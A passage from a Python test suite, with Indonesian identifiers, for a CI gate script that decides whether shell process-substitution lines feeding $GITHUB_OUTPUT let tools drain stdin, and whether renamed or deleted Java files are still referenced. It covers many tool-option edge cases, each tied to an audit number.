                        'tsv-summarize -Wfalse huruf zona lipat + ekor bool: gerbang menolak (Audit 2544)', False)

    skenario_substitusi(tmp, 'sub1629',
                        '> >(tsv-summarize -Xtrue --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -Xtrue huruf zona lipat + ekor bool: gerbang menolak (Audit 2544)', False)

    sub1630 = klon(tmp, "sub1630")
    lama1630 = os.path.join(
        sub1630, "app", "src", "main", "java",
        "com", "tasirin", "vaultwardenhost", "DialogAman.java")
    baru1630 = os.path.join(
        sub1630, "app", "src", "main", "java",
        "com", "tasirin", "vaultwardenhost", "DialogAmanBaru.java")
    git(sub1630, "mv", lama1630, baru1630)
    with open(baru1630, encoding="utf-8") as f:
        isi1630 = f.read()
    with open(baru1630, "w", encoding="utf-8") as f:
        f.write(isi1630.replace("DialogAman", "DialogAmanBaru"))
    git(sub1630, "add", "-A")
    git(sub1630, "commit", "-q", "-m", "rename DialogAman")
    rc, out = jalan(sub1630,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("rename berkas masih dirujuk (rentang): gerbang gagal (Audit 2546)",
            rc != 0 and rc != 124 and "DialogAman" in out)
    shutil.rmtree(sub1630, ignore_errors=True)
    sub1631 = klon(tmp, "sub1631")
    lama1631 = os.path.join(
        sub1631, "app", "src", "main", "java",
        "com", "tasirin", "vaultwardenhost", "DialogAman.java")
    baru1631 = os.path.join(
        sub1631, "app", "src", "main", "java",
        "com", "tasirin", "vaultwardenhost", "DialogAmanBaru.java")
    git(sub1631, "mv", lama1631, baru1631)
    with open(baru1631, encoding="utf-8") as f:
        isi1631 = f.read()
    with open(baru1631, "w", encoding="utf-8") as f:
        f.write(isi1631.replace("DialogAman", "DialogAmanBaru"))
    git(sub1631, "add", "-A")
    rc, out = jalan(sub1631, [sys.executable, GERBANG, "--semua"])
    periksa("rename berkas masih dirujuk (lokal): gerbang gagal (Audit 2546)",
            rc != 0 and rc != 124 and "DialogAman" in out)
    shutil.rmtree(sub1631, ignore_errors=True)
    skenario_substitusi(tmp, 'sub1632',
                        '> >(tsv-uniq -htrue; cat >> "$GITHUB_OUTPUT")',
                        'tsv-uniq -htrue ekor nempel bantuan implisit (alat berhenti): gerbang lolos (Audit 2553)', True)

    skenario_substitusi(tmp, 'sub1633',
                        '> >(tsv-uniq -Vtrue; cat >> "$GITHUB_OUTPUT")',
                        'tsv-uniq -Vtrue ekor version true (alat berhenti): gerbang lolos (Audit 2553)', True)

    skenario_substitusi(tmp, 'sub1634',
                        '> >(csv2tsv -Vtrue; cat >> "$GITHUB_OUTPUT")',
                        'csv2tsv -Vtrue ekor version true (alat berhenti): gerbang lolos (Audit 2553)', True)

    skenario_substitusi(tmp, 'sub1635',
                        '> >(tsv-summarize -Vtrue --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -Vtrue ekor version true (alat berhenti): gerbang lolos (Audit 2553)', True)

    skenario_substitusi(tmp, 'sub1636',
                        '> >(tsv-uniq -Vfalse; cat >> "$GITHUB_OUTPUT")',
                        'tsv-uniq -Vfalse ekor version false (alat jalan): gerbang menolak (Audit 2553)', False)

    skenario_substitusi(tmp, 'sub1637',
                        '> >(tsv-summarize --bogus --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize --bogus nama panjang hantu (alat mati): gerbang lolos (Audit 2554)', True)

    skenario_substitusi(tmp, 'sub1638',
                        '> >(tsv-summarize --HEADER=false --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize --HEADER kapital pulau caseSensitive (alat mati): gerbang lolos (Audit 2554)', True)

    skenario_substitusi(tmp, 'sub1639',
                        '> >(tsv-join --bogus -f x; cat >> "$GITHUB_OUTPUT")',
                        'tsv-join --bogus nama panjang hantu (alat mati): gerbang lolos (Audit 2554)', True)

    skenario_substitusi(tmp, 'sub1640',
                        '> >(tsv-join -f x; cat >> "$GITHUB_OUTPUT")',
                        'tsv-join -f x tanpa berkas data (menguras): gerbang menolak (Audit 2554)', False)

    skenario_substitusi(tmp, 'sub1641',
                        '> >(tsv-summarize -d --bogus --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -d nilai mirip-opsi membunuh alat (receiver char): gerbang lolos (Audit 2573, koreksi 2560)', True)

    skenario_substitusi(tmp, 'sub1642',
                        '> >(tsv-summarize --delimiter --bogus --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize --delimiter nilai mirip-opsi membunuh alat (receiver char): gerbang lolos (Audit 2573, koreksi 2560)', True)

    skenario_substitusi(tmp, 'sub1643',
                        '> >(tsv-summarize -r --bogus --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -r memakan --bogus sebagai nilai (alat jalan): gerbang menolak (Audit 2560)', False)

    skenario_substitusi(tmp, 'sub1644',
                        '> >(tsv-summarize -d --bogus; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -d --bogus tanpa operator (tak menguras): gerbang lolos (Audit 2560)', True)

    skenario_substitusi(tmp, 'sub1645',
                        '> >(tsv-summarize --help-verbose --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize --help-verbose informasional (alat berhenti): gerbang lolos (Audit 2566)', True)

    skenario_substitusi(tmp, 'sub1646',
                        '> >(tsv-summarize --help-fields --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize --help-fields informasional (alat berhenti): gerbang lolos (Audit 2566)', True)

    skenario_substitusi(tmp, 'sub1647',
                        '> >(tsv-summarize --help-options --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize --help-options tak terdaftar (alat mati): gerbang lolos (Audit 2566)', True)

    skenario_substitusi(tmp, 'sub1648',
                        '> >(tsv-summarize --HELP-VERBOSE --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize --HELP-VERBOSE terlipat zona caseInsensitive (alat berhenti): gerbang lolos (Audit 2566)', True)

    skenario_substitusi(tmp, 'sub1649',
                        '> >(tsv-join -Vtrue -f x; cat >> "$GITHUB_OUTPUT")',
                        'tsv-join -Vtrue ekor version (alat berhenti): gerbang lolos (Audit 2567)', True)

    skenario_substitusi(tmp, 'sub1650',
                        '> >(tsv-join -htrue -f x; cat >> "$GITHUB_OUTPUT")',
                        'tsv-join -htrue ekor help (alat berhenti): gerbang lolos (Audit 2567)', True)

    skenario_substitusi(tmp, 'sub1651',
                        '> >(tsv-select -Vtrue -f 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-select -Vtrue ekor version (alat berhenti): gerbang lolos (Audit 2567)', True)

    skenario_substitusi(tmp, 'sub1652',
                        '> >(tsv-select -htrue -f 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-select -htrue ekor help (alat berhenti): gerbang lolos (Audit 2567)', True)

    skenario_substitusi(tmp, 'sub1653',
                        '> >(tsv-filter -Vtrue --le 1:5; cat >> "$GITHUB_OUTPUT")',
                        'tsv-filter -Vtrue ekor version (alat berhenti): gerbang lolos (Audit 2567)', True)

    skenario_substitusi(tmp, 'sub1654',
                        '> >(tsv-filter -htrue --le 1:5; cat >> "$GITHUB_OUTPUT")',
                        'tsv-filter -htrue ekor help (alat berhenti): gerbang lolos (Audit 2567)', True)

    skenario_substitusi(tmp, 'sub1655',
                        '> >(tsv-append -Vtrue; cat >> "$GITHUB_OUTPUT")',
                        'tsv-append -Vtrue ekor version (alat berhenti): gerbang lolos (Audit 2567)', True)

    skenario_substitusi(tmp, 'sub1656',
                        '> >(tsv-append -htrue; cat >> "$GITHUB_OUTPUT")',
                        'tsv-append -htrue ekor help (alat berhenti): gerbang lolos (Audit 2567)', True)

    skenario_substitusi(tmp, 'sub1657',
                        '> >(tsv-select -Vfalse -f 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-select -Vfalse ekor version false (alat jalan): gerbang menolak (Audit 2567)', False)

    skenario_substitusi(tmp, 'sub1658',
                        '> >(tsv-join -Vfalse -f x; cat >> "$GITHUB_OUTPUT")',
                        'tsv-join -Vfalse ekor version false (alat jalan): gerbang menolak (Audit 2567)', False)

    sub1659 = klon(tmp, "sub1659")
    tab1659 = os.path.join(
        sub1659, "app", "src", "main", "java",
        "com", "tasirin", "vaultwardenhost", "Kelas\tTab.java")
    rujuk1659 = os.path.join(
        sub1659, "app", "src", "main", "java",
        "com", "tasirin", "vaultwardenhost", "UjiTab.java")
    with open(tab1659, "w", encoding="utf-8") as f:
        f.write("package com.tasirin.vaultwardenhost;\n\nclass KelasTab {\n" "    static int satu() {\n        return 1;\n    }\n" "    static int dua() {\n        return 2;\n    }\n}\n")
    with open(rujuk1659, "w", encoding="utf-8") as f:
        f.write("package com.tasirin.vaultwardenhost;\n\n"
                "class UjiTab {\n"
                "    static final String NAMA = \"Kelas\tTab\";\n}\n")
    git(sub1659, "add", "-A")
    git(sub1659, "commit", "-q", "-m", "dasar berkas tab")
    baru1659 = os.path.join(
        sub1659, "app", "src", "main", "java",
        "com", "tasirin", "vaultwardenhost", "KelasTabBaru.java")
    git(sub1659, "mv", tab1659, baru1659)
    with open(baru1659, encoding="utf-8") as f:
        isi1659 = f.read()
    with open(baru1659, "w", encoding="utf-8") as f:
        f.write(isi1659.replace("KelasTab", "KelasTabBaru"))
    git(sub1659, "add", "-A")
    git(sub1659, "commit", "-q", "-m", "rename berkas tab")
    rc, out = jalan(sub1659,
                    [sys.executable, GERBANG,
                     "--rentang", "HEAD~1..HEAD"])
    periksa("rename berkas bernama TAB masih dirujuk (rentang): gerbang gagal (Audit 2568)",
            rc != 0 and rc != 124 and "Kelas\tTab" in out)
    shutil.rmtree(sub1659, ignore_errors=True)
    sub1660 = klon(tmp, "sub1660")
    tab1660 = os.path.join(
        sub1660, "app", "src", "main", "java",
        "com", "tasirin", "vaultwardenhost", "Kelas\tTab.java")
    rujuk1660 = os.path.join(
        sub1660, "app", "src", "main", "java",
        "com", "tasirin", "vaultwardenhost", "UjiTab.java")
    with open(tab1660, "w", encoding="utf-8") as f:
        f.write("package com.tasirin.vaultwardenhost;\n\nclass KelasTab {\n" "    static int satu() {\n        return 1;\n    }\n" "    static int dua() {\n        return 2;\n    }\n}\n")
    with open(rujuk1660, "w", encoding="utf-8") as f:
        f.write("package com.tasirin.vaultwardenhost;\n\n"
                "class UjiTab {\n"
                "    static final String NAMA = \"Kelas\tTab\";\n}\n")
    git(sub1660, "add", "-A")
    git(sub1660, "commit", "-q", "-m", "dasar berkas tab")
    git(sub1660, "rm", "-q", tab1660)
    rc, out = jalan(sub1660, [sys.executable, GERBANG, "--semua"])
    periksa("hapus berkas bernama TAB masih dirujuk (lokal): gerbang gagal (Audit 2568)",
            rc != 0 and rc != 124 and "Kelas\tTab" in out)
    shutil.rmtree(sub1660, ignore_errors=True)
    skenario_substitusi(tmp, 'sub1661',
                        '> >(tsv-summarize -v --bogus --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -v nilai mirip-opsi membunuh alat (receiver char): gerbang lolos (Audit 2573)', True)

    skenario_substitusi(tmp, 'sub1662',
                        '> >(tsv-summarize -d , --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -d nilai satu char sah termakan (alat jalan): gerbang menolak (Audit 2573)', False)

    skenario_substitusi(tmp, 'sub1663',
                        '> >(tsv-summarize -dxy --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -dxy nilai nempel bukan satu char (alat mati): gerbang lolos (Audit 2573)', True)

    skenario_substitusi(tmp, 'sub1664',
                        '> >(tsv-summarize --delimiter=xy --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize --delimiter=xy nilai nempel bukan satu char (alat mati): gerbang lolos (Audit 2573)', True)

    skenario_substitusi(tmp, 'sub1665',
                        '> >(tsv-summarize -g --bogus --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -g memakan --bogus sebagai nilai callback (alat jalan): gerbang menolak (Audit 2574)', False)

    skenario_substitusi(tmp, 'sub1666',
                        '> >(tsv-summarize --sum --bogus; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize --sum memakan --bogus sebagai nilai operator (alat jalan): gerbang menolak (Audit 2574)', False)

    skenario_substitusi(tmp, 'sub1667',
                        '> >(tsv-summarize -p abc --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -p nilai bukan uint membunuh alat (receiver numerik): gerbang lolos (Audit 2574)', True)

    skenario_substitusi(tmp, 'sub1668',
                        '> >(tsv-summarize -p1x --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -p1x nilai nempel bukan uint (alat mati): gerbang lolos (Audit 2574)', True)

    skenario_substitusi(tmp, 'sub1669',
                        '> >(tsv-summarize -r --help-verbose --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -r --help-verbose adalah nilai -r (alat jalan): gerbang menolak (Audit 2575)', False)

    skenario_substitusi(tmp, 'sub1670',
                        '> >(tsv-summarize -r -h --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -r -h adalah nilai -r (alat jalan): gerbang menolak (Audit 2575)', False)

    skenario_substitusi(tmp, 'sub1671',
                        '> >(tsv-summarize -g --help-verbose --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -g --help-verbose adalah nilai -g (alat jalan): gerbang menolak (Audit 2575)', False)

    skenario_substitusi(tmp, 'sub1672',
                        '> >(tsv-summarize -r --help --sum 1; cat >> "$GITHUB_OUTPUT")',
                        'tsv-summarize -r --help adalah nilai -r di penjaga generik (alat jalan): gerbang menolak (Audit 2575)', False)

    skenario_substitusi(tmp, 'sub1673',
                        '> >(grep --hel pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --hel singkatan tak ambigu --help: gerbang lolos (Audit 2578)', True)

    skenario_substitusi(tmp, 'sub1674',
                        '> >(grep --vers pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --vers singkatan tak ambigu --version: gerbang lolos (Audit 2578)', True)

    skenario_substitusi(tmp, 'sub1675',
                        '> >(sed --hel s/a/b/; cat >> "$GITHUB_OUTPUT")',
                        'sed --hel singkatan tak ambigu --help: gerbang lolos (Audit 2578)', True)

    skenario_substitusi(tmp, 'sub1676',
                        '> >(sort --hel; cat >> "$GITHUB_OUTPUT")',
                        'sort --hel singkatan tak ambigu --help: gerbang lolos (Audit 2578)', True)

    skenario_substitusi(tmp, 'sub1677',
                        '> >(awk --hel BEGIN; cat >> "$GITHUB_OUTPUT")',
                        'awk --hel singkatan tak ambigu --help: gerbang lolos (Audit 2578)', True)

    skenario_substitusi(tmp, 'sub1678',
                        '> >(grep --lab --help pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --lab --help adalah nilai --label (alat jalan): gerbang menolak (Audit 2578)', False)

    skenario_substitusi(tmp, 'sub1679',
                        '> >(grep --bogus pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --bogus opsi asing (alat mati): gerbang lolos (Audit 2579)', True)

    skenario_substitusi(tmp, 'sub1680',
                        '> >(grep --f pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --f singkatan ambigu (alat mati): gerbang lolos (Audit 2579)', True)

    skenario_substitusi(tmp, 'sub1681',
                        '> >(grep -Q pola; cat >> "$GITHUB_OUTPUT")',
                        'grep -Q huruf asing (alat mati): gerbang lolos (Audit 2579)', True)

    skenario_substitusi(tmp, 'sub1682',
                        '> >(sed --bogus s/a/b/; cat >> "$GITHUB_OUTPUT")',
                        'sed --bogus opsi asing (alat mati): gerbang lolos (Audit 2579)', True)

    skenario_substitusi(tmp, 'sub1683',
                        '> >(sort --bogus; cat >> "$GITHUB_OUTPUT")',
                        'sort --bogus opsi asing (alat mati): gerbang lolos (Audit 2579)', True)

    skenario_substitusi(tmp, 'sub1684',
                        '> >(sort --vers; cat >> "$GITHUB_OUTPUT")',
                        'sort --vers singkatan ambigu versi (alat mati): gerbang lolos (Audit 2579)', True)

    skenario_substitusi(tmp, 'sub1685',
                        '> >(head --bogus; cat >> "$GITHUB_OUTPUT")',
                        'head --bogus opsi asing (alat mati): gerbang lolos (Audit 2579)', True)

    skenario_substitusi(tmp, 'sub1686',
                        '> >(jq --bogus .; cat >> "$GITHUB_OUTPUT")',
                        'jq --bogus opsi asing (alat mati): gerbang lolos (Audit 2579)', True)

    skenario_substitusi(tmp, 'sub1687',
                        '> >(jq --hel .; cat >> "$GITHUB_OUTPUT")',
                        'jq --hel bukan singkatan bagi jq (alat mati): gerbang lolos (Audit 2579)', True)

    skenario_substitusi(tmp, 'sub1688',
                        '> >(rg --bogus pola; cat >> "$GITHUB_OUTPUT")',
                        'rg --bogus opsi asing (alat mati): gerbang lolos (Audit 2579)', True)

    skenario_substitusi(tmp, 'sub1689',
                        '> >(rg --hel pola; cat >> "$GITHUB_OUTPUT")',
                        'rg --hel bukan singkatan bagi rg (alat mati): gerbang lolos (Audit 2579)', True)

    skenario_substitusi(tmp, 'sub1690',
                        '> >(yq --bogus .; cat >> "$GITHUB_OUTPUT")',
                        'yq --bogus opsi asing (alat mati): gerbang lolos (Audit 2579)', True)

    skenario_substitusi(tmp, 'sub1691',
                        '> >(sort --output --help; cat >> "$GITHUB_OUTPUT")',
                        'sort --output --help: --help nilai opsi, alat menguras: gerbang gagal (Audit 2591)', False)

    skenario_substitusi(tmp, 'sub1692',
                        '> >(sort -o --help; cat >> "$GITHUB_OUTPUT")',
                        'sort -o --help: --help nilai -o, alat menguras: gerbang gagal (Audit 2591)', False)

    skenario_substitusi(tmp, 'sub1693',
                        '> >(paste -d --help; cat >> "$GITHUB_OUTPUT")',
                        'paste -d --help: --help nilai -d, alat menguras: gerbang gagal (Audit 2591)', False)

    skenario_substitusi(tmp, 'sub1694',
                        '> >(tac -s --help; cat >> "$GITHUB_OUTPUT")',
                        'tac -s --help: --help nilai -s, alat menguras: gerbang gagal (Audit 2591)', False)

    skenario_substitusi(tmp, 'sub1695',
                        '> >(cut -f1 -d: --output-delimiter --help; cat >> "$GITHUB_OUTPUT")',
                        'cut --output-delimiter --help: --help nilai opsi, alat menguras: gerbang gagal (Audit 2591)', False)

    skenario_substitusi(tmp, 'sub1697',
                        '> >(sort --help; cat >> "$GITHUB_OUTPUT")',
                        'sort --help murni informasional: gerbang lolos (Audit 2591)', True)

    skenario_substitusi(tmp, 'sub1696',
                        '> >(sqlite3 -cmd --help db.sqlite; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 -cmd --help: --help nilai -cmd, stdin tereksekusi: gerbang gagal (Audit 2592)', False)

    skenario_substitusi(tmp, 'sub1698',
                        '> >(sqlite3 --help db.sqlite; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 --help murni informasional: gerbang lolos (Audit 2592)', True)

    skenario_substitusi(tmp, 'sub1699',
                        '> >(rg --max-count --help pola; cat >> "$GITHUB_OUTPUT")',
                        'rg --max-count --help: nilai bukan angka, alat mati di parser: gerbang lolos (Audit 2619)', True)

    skenario_substitusi(tmp, 'sub1700',
                        '> >(grep -m --help pola; cat >> "$GITHUB_OUTPUT")',
                        'grep -m --help: nilai bukan angka, alat mati di parser: gerbang lolos (Audit 2619)', True)

    skenario_substitusi(tmp, 'sub1701',
                        '> >(rg --max-count=abc pola; cat >> "$GITHUB_OUTPUT")',
                        'rg --max-count=abc: nilai nempel bukan angka, alat mati: gerbang lolos (Audit 2619)', True)

    skenario_substitusi(tmp, 'sub1702',
                        '> >(grep -mabc pola; cat >> "$GITHUB_OUTPUT")',
                        'grep -mabc: ekor klaster bukan angka, alat mati: gerbang lolos (Audit 2619)', True)

    skenario_substitusi(tmp, 'sub1703',
                        '> >(rg --max-count 5 pola; cat >> "$GITHUB_OUTPUT")',
                        'rg --max-count 5 pola: angka sah, alat menguras: gerbang gagal (Audit 2619)', False)

    skenario_substitusi(tmp, 'sub1704',
                        '> >(grep -m 2 pola; cat >> "$GITHUB_OUTPUT")',
                        'grep -m 2 pola: angka sah, alat menguras: gerbang gagal (Audit 2619)', False)

    skenario_substitusi(tmp, 'sub1705',
                        '> >(tsv-sample -n --bogus; cat >> "$GITHUB_OUTPUT")',
                        'tsv-sample -n --bogus: penerima ulong mati di getopt: gerbang lolos (Audit 2620)', True)

    skenario_substitusi(tmp, 'sub1706',
                        '> >(tsv-sample -p abc; cat >> "$GITHUB_OUTPUT")',
                        'tsv-sample -p abc: penerima double mati di getopt: gerbang lolos (Audit 2620)', True)

    skenario_substitusi(tmp, 'sub1707',
                        '> >(tsv-split -l --bogus; cat >> "$GITHUB_OUTPUT")',
                        'tsv-split -l --bogus: penerima size_t mati di getopt: gerbang lolos (Audit 2620)', True)

    skenario_substitusi(tmp, 'sub1708',
                        '> >(csv2tsv -c ,,; cat >> "$GITHUB_OUTPUT")',
                        "csv2tsv -c ',,': penerima char mati di getopt: gerbang lolos (Audit 2620)", True)

    skenario_substitusi(tmp, 'sub1709',
                        '> >(tsv-sample -n 5; cat >> "$GITHUB_OUTPUT")',
                        'tsv-sample -n 5: angka sah, alat menguras: gerbang gagal (Audit 2620)', False)

    skenario_substitusi(tmp, 'sub1710',
                        '> >(csv2tsv -c ,; cat >> "$GITHUB_OUTPUT")',
                        "csv2tsv -c ',': char sah, alat menguras: gerbang gagal (Audit 2620)", False)

    skenario_substitusi(tmp, 'sub1711',
                        '> >(sort -ro --help; cat >> "$GITHUB_OUTPUT")',
                        'sort -ro --help: --help nilai -o klaster, alat menguras: gerbang gagal (Audit 2622)', False)

    skenario_substitusi(tmp, 'sub1712',
                        '> >(tac -rs --help; cat >> "$GITHUB_OUTPUT")',
                        'tac -rs --help: --help nilai -s klaster, alat menguras: gerbang gagal (Audit 2622)', False)

    skenario_substitusi(tmp, 'sub1713',
                        '> >(sort -or --help; cat >> "$GITHUB_OUTPUT")',
                        'sort -or --help: nilai -o nempel di klaster, --help informasional: gerbang lolos (Audit 2622)', True)

    skenario_substitusi(tmp, 'sub1714',
                        '> >(sqlite3 -lookaside 100 --help db.sqlite; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 -lookaside 100 --help: --help nilai kedua -lookaside, stdin tereksekusi: gerbang gagal (Audit 2623)', False)

    skenario_substitusi(tmp, 'sub1715',
                        '> >(sqlite3 -pagecache 10 --help db.sqlite; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 -pagecache 10 --help: --help nilai kedua -pagecache, stdin tereksekusi: gerbang gagal (Audit 2623)', False)

    skenario_substitusi(tmp, 'sub1716',
                        '> >(grep --max-c --help pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --max-c --help: singkatan --max-count, nilai bukan angka, alat mati: gerbang lolos (Audit 2625)', True)

    skenario_substitusi(tmp, 'sub1717',
                        '> >(grep --max-c 1 pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --max-c 1 pola: singkatan unik terselesaikan, alat menguras: gerbang gagal (Audit 2625)', False)

    skenario_substitusi(tmp, 'sub1718',
                        '> >(head -n abc; cat >> "$GITHUB_OUTPUT")',
                        'head -n abc: nilai bukan angka, alat mati sebelum membaca: gerbang lolos (Audit 2626)', True)

    skenario_substitusi(tmp, 'sub1719',
                        '> >(head -n 5; cat >> "$GITHUB_OUTPUT")',
                        'head -n 5: nilai sah, alat menguras: gerbang gagal (Audit 2626)', False)

    skenario_substitusi(tmp, 'sub1720',
                        '> >(tsv-sample -v abc; cat >> "$GITHUB_OUTPUT")',
                        'tsv-sample -v abc: penerima uint seed-value, alat mati di getopt: gerbang lolos (Audit 2627)', True)

    skenario_substitusi(tmp, 'sub1721',
                        '> >(tsv-sample -v 42; cat >> "$GITHUB_OUTPUT")',
                        'tsv-sample -v 42: nilai sah, alat menguras: gerbang gagal (Audit 2627)', False)

    skenario_substitusi(tmp, 'sub1722',
                        '> >(tsv-split --max-open-files abc; cat >> "$GITHUB_OUTPUT")',
                        'tsv-split --max-open-files abc: penerima uint, alat mati di getopt: gerbang lolos (Audit 2628)', True)

    skenario_substitusi(tmp, 'sub1723',
                        '> >(tsv-split -v 7; cat >> "$GITHUB_OUTPUT")',
                        'tsv-split -v 7: nilai sah, alat menguras: gerbang gagal (Audit 2628)', False)

    skenario_substitusi(tmp, 'sub1724',
                        '> >(tsv-pretty -m abc; cat >> "$GITHUB_OUTPUT")',
                        'tsv-pretty -m abc: penerima size_t, alat mati di getopt: gerbang lolos (Audit 2629)', True)

    skenario_substitusi(tmp, 'sub1725',
                        '> >(tsv-pretty -m 5; cat >> "$GITHUB_OUTPUT")',
                        'tsv-pretty -m 5: nilai sah, alat menguras: gerbang gagal (Audit 2629)', False)

    skenario_substitusi(tmp, 'sub1726',
                        '> >(grep --null pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --null pola: opsi eksak menang atas awalan --null-data, alat menguras: gerbang gagal (Audit 2638)', False)

    skenario_substitusi(tmp, 'sub1727',
                        '> >(grep --binary pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --binary pola: opsi eksak menang atas awalan --binary-files, alat menguras: gerbang gagal (Audit 2638)', False)

    skenario_substitusi(tmp, 'sub1728',
                        '> >(grep -m 1; cat >> "$GITHUB_OUTPUT")',
                        'grep -m 1 tanpa pola: alat mati usage rc=2, tak menguras: gerbang lolos (Audit 2639)', True)

    skenario_substitusi(tmp, 'sub1729',
                        '> >(grep --pattern pola; cat >> "$GITHUB_OUTPUT")',
                        'grep --pattern pola: opsi hantu, alat mati unrecognized option: gerbang lolos (Audit 2639)', True)

    skenario_substitusi(tmp, 'sub1730',
                        '> >(sed -n; cat >> "$GITHUB_OUTPUT")',
                        'sed -n tanpa skrip: alat mati usage rc=1, tak menguras: gerbang lolos (Audit 2640)', True)

    skenario_substitusi(tmp, 'sub1731',
                        '> >(awk; cat >> "$GITHUB_OUTPUT")',
                        'awk telanjang: mawk keluar usage tanpa membaca stdin: gerbang lolos (Audit 2641)', True)

    skenario_substitusi(tmp, 'sub1732',
                        '> >(cut -s; cat >> "$GITHUB_OUTPUT")',
                        'cut -s tanpa opsi daftar: alat mati must specify a list, tak menguras: gerbang lolos (Audit 2642)', True)

    skenario_substitusi(tmp, 'sub1733',
                        '> >(tr a; cat >> "$GITHUB_OUTPUT")',
                        'tr a satu set tanpa -d/-s: alat mati two strings must be given, tak menguras: gerbang lolos (Audit 2643)', True)

    skenario_substitusi(tmp, 'sub1734',
                        '> >(sqlite3 --bogus; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 --bogus: shell mati unknown option rc=1, tak menguras: gerbang lolos (Audit 2644)', True)

    skenario_substitusi(tmp, 'sub1735',
                        '> >(cat --bogus; cat >> "$GITHUB_OUTPUT")',
                        'cat --bogus: alat mati unrecognized option, tak menguras: gerbang lolos (Audit 2645)', True)

    skenario_substitusi(tmp, 'sub1736',
                        '> >(tee -x; cat >> "$GITHUB_OUTPUT")',
                        'tee -x: huruf asing membunuh alat, tak menguras: gerbang lolos (Audit 2645)', True)

    skenario_substitusi(tmp, 'sub1737',
                        '> >(csvlook --bogus; cat >> "$GITHUB_OUTPUT")',
                        'csvlook --bogus: argparse mati rc=2 unrecognized, tak menguras: gerbang lolos (Audit 2646)', True)

    skenario_substitusi(tmp, 'sub1738',
                        '> >(tsv-pretty -E -lfoo; cat >> "$GITHUB_OUTPUT")',
                        'tsv-pretty -E -lfoo: -lfoo nilai -E (pulau caseSensitive), alat menguras: gerbang gagal (Audit 2647)', False)

    skenario_substitusi(tmp, 'sub1739',
                        '> >(sqlite3 -cmd "-lookaside" --help; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 -cmd -lookaside: nilai -cmd syntax error di prepare, alat mati tanpa membaca: gerbang lolos (Audit 2653)', True)

    skenario_substitusi(tmp, 'sub1740',
                        '> >(rg --glob x pola; cat >> "$GITHUB_OUTPUT")',
                        'rg --glob x pola: nilai --glob tertelan pembawa khas rg, pola terisi, alat menguras: gerbang gagal (Audit 2654)', False)

    skenario_substitusi(tmp, 'sub1741',
                        '> >(rg -j 2 pola; cat >> "$GITHUB_OUTPUT")',
                        'rg -j 2 pola: nilai -j tertelan, alat menguras: gerbang gagal (Audit 2654)', False)

    skenario_substitusi(tmp, 'sub1742',
                        '> >(grep -; cat >> "$GITHUB_OUTPUT")',
                        'grep -: strip adalah pola grep, alat menguras stdin: gerbang gagal (Audit 2655)', False)

    skenario_substitusi(tmp, 'sub1743',
                        '> >(fmt -10; cat >> "$GITHUB_OUTPUT")',
                        'fmt -10: penerima angka warisan sah, alat menguras: gerbang gagal (Audit 2656)', False)

    skenario_substitusi(tmp, 'sub1744',
                        '> >(sqlite3 -maxsize 100 :memory:; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 -maxsize 100 :memory:: nilai opsi bukan operand, SQL dari stdin jalan, alat menguras: gerbang gagal (Audit 2657)', False)

    skenario_substitusi(tmp, 'sub1745',
                        '> >(sqlite3 -lookaside 100 8 :memory:; cat >> "$GITHUB_OUTPUT")',
                        'sqlite3 -lookaside 100 8 :memory:: dua nilai tertelan, SQL dari stdin jalan, alat menguras: gerbang gagal (Audit 2658)', False)

    skenario_substitusi(tmp, 'sub1746',
                        '> >(od -w10; cat >> "$GITHUB_OUTPUT")',
                        'od -w10: lebar nempel sah, alat menguras: gerbang gagal (Audit 2659)', False)

    skenario_substitusi(tmp, 'sub1747',
                        '> >(tr --del a; cat >> "$GITHUB_OUTPUT")',
                        'tr --del a: singkatan unik --delete, alat menguras: gerbang gagal (Audit 2660)', False)

    skenario_substitusi(tmp, 'sub1748',
                        '> >(awk -x; cat >> "$GITHUB_OUTPUT")',
                        'awk -x: opsi asing membunuh mawk sebelum membaca, alat mati: gerbang lolos (Audit 2661)', True)

    skenario_substitusi(tmp, 'sub1749',
                        '> >(tr --bogus a b; cat >> "$GITHUB_OUTPUT")',
